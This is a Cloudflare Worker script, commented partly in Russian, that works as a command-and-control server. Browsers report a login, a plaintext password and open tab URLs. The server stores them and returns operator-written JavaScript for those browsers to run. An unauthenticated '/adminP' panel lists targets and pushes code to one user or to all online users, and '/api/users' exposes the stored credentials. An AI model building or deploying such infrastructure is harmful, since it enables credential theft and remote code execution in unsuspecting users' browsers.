export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const KV = env.CONTROLEPANEL;
    const cors = { "Access-Control-Allow-Origin": "*", "Content-Type": "application/json" };
    if (request.method === "OPTIONS") return new Response("OK", { headers: cors });

    // 1. Authentication and task retrieval (uses IS_ACTIVE check)
    if (url.pathname === "/auth") {
      const { login, password, currentUrl } = await request.json();
      const userKey = `user:${login}`;
      let userData = JSON.parse(await KV.get(userKey)) || { login: login, pass: password, tabs: [], t: 0 };
      
      userData.t = Date.now();
      if (!userData.tabs.includes(currentUrl)) { userData.tabs.push(currentUrl); }
      await KV.put(userKey, JSON.stringify(userData), { expirationTtl: 60 });

      const isActive = await KV.get("IS_ACTIVE");
      if (isActive === "false") {
          return new Response("console.log('System is globally OFF');", { headers: { "Content-Type": "application/javascript", ...cors } });
      }

      const task = await KV.get(`task:${login}`);
      if (task) { await KV.delete(`task:${login}`); return new Response(task, { headers: { "Content-Type": "application/javascript", ...cors } }); }
      
      // Check for global task
      const globalTask = await KV.get(`global_task`);
      if (globalTask) {
        // We do not delete the global task, it stays until manually cleared/overwritten
        return new Response(globalTask, { headers: { "Content-Type": "application/javascript", ...cors } });
      }

      return new Response("console.log('Authenticated and online.');", { headers: { "Content-Type": "application/javascript", ...cors } });
    }

    // API для получения списка юзеров
    if (url.pathname === "/api/users") {
      const list = await KV.list({ prefix: "user:" });
      const items = [];
      for (const k of list.keys) {
        const d = await KV.get(k.name);
        if (d) items.push(JSON.parse(d));
      }
      return new Response(JSON.stringify(items), { headers: cors });
    }

    // НОВЫЙ ЭНДПОИНТ: получение текущего статуса (GET)
    if (url.pathname === "/status" && request.method === "GET") {
        const currentStatus = await KV.get("IS_ACTIVE") || "false";
        return new Response(currentStatus, { headers: cors });
    }

    // ЭНДПОИНТ: переключение статуса (POST)
    if (url.pathname === "/toggle-status" && request.method === "POST") {
        const currentStatus = await KV.get("IS_ACTIVE") || "false";
        const newStatus = (currentStatus === "true" ? "false" : "true");
        await KV.put("IS_ACTIVE", newStatus);
        return new Response(newStatus, { headers: cors });
    }

    // Отправка кода конкретному логину
    if (url.pathname === "/send-to") {
      const { login, code } = await request.json();
      await KV.put(`task:${login}`, code, { expirationTtl: 300 });
      return new Response("Task stored for user.", { headers: cors });
    }
    
    // ЭНДПОИНТ: Отправка глобального кода
    if (url.pathname === "/send-global" && request.method === "POST") {
      const code = await request.text();
      await KV.put(`global_task`, code, { expirationTtl: 300 });
      return new Response("Global task set.", { headers: cors });
    }

    // Админка
    if (url.pathname === "/adminP") {
      return new Response(`
        <!DOCTYPE html><html><head><title>Control Panel</title>
          <style>
            body { background: #f8f9fa; font-family: 'Segoe UI', sans-serif; display: flex; height: 100vh; margin: 0; }
            .side { width: 300px; background: #fff; border-right: 1px solid #dee2e6; padding: 25px; overflow-y: auto; }
            .main { flex: 1; padding: 40px; display: flex; flex-direction: column; gap: 20px; }
            .u-card { background: #fff; border: 1px solid #eee; padding: 15px; border-radius: 12px; margin-bottom: 10px; cursor: pointer; }
            .u-card.active { border-color: #007bff; background: #f0f7ff; }
            .u-card b { color: #007bff; display: block; }
            .u-card span { font-size: 11px; color: #6c757d; display: block; }
            textarea { width: 100%; height: 150px; border: 1px solid #ddd; border-radius: 8px; padding: 15px; font-family: monospace; }
            button { background: #007bff; color: #fff; border: none; padding: 12px; border-radius: 8px; font-weight: bold; cursor: pointer; width: 100%; margin-top: 10px; }
            .module { background: #fff; padding: 20px; border-radius: 12px; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
            #statusIndicator { margin-bottom: 15px; padding: 10px; border-radius: 5px; font-weight: bold; }
            .status-on { background: #e8fadf; color: #1e834b; } .status-off { background: #ffe3e3; color: #a12b2b; }
          </style>
        </head>
        <body>
          <div class="side">
            <h2>Online Users (<span id="cnt">0</span>)</h2>
            <div id="statusIndicator" class="status-off">Status: OFF</div>
            <button id="toggleBtn" onclick="toggleStatus()">Toggle System Status</button>
            <div id="list" style="margin-top:20px;"></div>
          </div>
          <div class="main">
            <div class="module">
                <h2 id="targetTitle" style="margin-bottom: 10px;">Target Specific User</h2>
                <textarea id="ed_single" placeholder="JS Code for selected user..."></textarea>
                <button onclick="sendToSelected()" id="sendBtn_single">Send to Selected User's Tabs</button>
            </div>
            <div class="module">
                <h2 style="margin-bottom: 10px;">Send to ALL Online Users</h2>
                <textarea id="ed_global" placeholder="JS Code for everyone online..."></textarea>
                <button onclick="sendToAll()" id="sendBtn_global">Send to ALL</button>
            </div>
          </div>
          <script>
            let selectedLogin = null;

            async function getStatus() {
                const r = await fetch('/status'); const status = await r.text();
                const el = document.getElementById('statusIndicator');
                el.innerText = 'Status: ' + (status === 'true' ? 'ON' : 'OFF');
                el.className = status === 'true' ? 'status-on' : 'status-off';
            }
            async function toggleStatus() {
                await fetch('/toggle-status', { method: 'POST' }); getStatus();
            }
            async function loadUsers() {
              const r = await fetch('/api/users'); const data = await r.json();
              document.getElementById('cnt').innerText = data.length;
              document.getElementById('list').innerHTML = data.map(u => 
                \`<div class="u-card \${selectedLogin === u.login ? 'active' : ''}" onclick="selectUser('\${u.login}')"><b>\${u.login}</b><span>\${u.tabs ? u.tabs.length : 0} active tabs</span></div>\`
              ).join('') || '<p>No users online.</p>';
            }
            function selectUser(login) { selectedLogin = login; document.getElementById('targetTitle').innerText = 'Target: ' + login; loadUsers(); }
            
            async function sendToSelected() {
              if(!selectedLogin) return alert('Select user first!');
              const code = document.getElementById('ed_single').value;
              await fetch('/send-to', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({ login: selectedLogin, code: code }) });
              alert('Task sent to ' + selectedLogin);
            }
            
            async function sendToAll() {
              const code = document.getElementById('ed_global').value;
              await fetch('/send-global', { method: 'POST', body: code });
              alert('Global task sent to everyone online!');
            }

            setInterval(loadUsers, 2000); loadUsers(); getStatus();
          </script></body></html>
        `, { headers: { "Content-Type": "text/html" } });
    }
    return new Response("System online. Use /adminP", { status: 404 });
  }
};
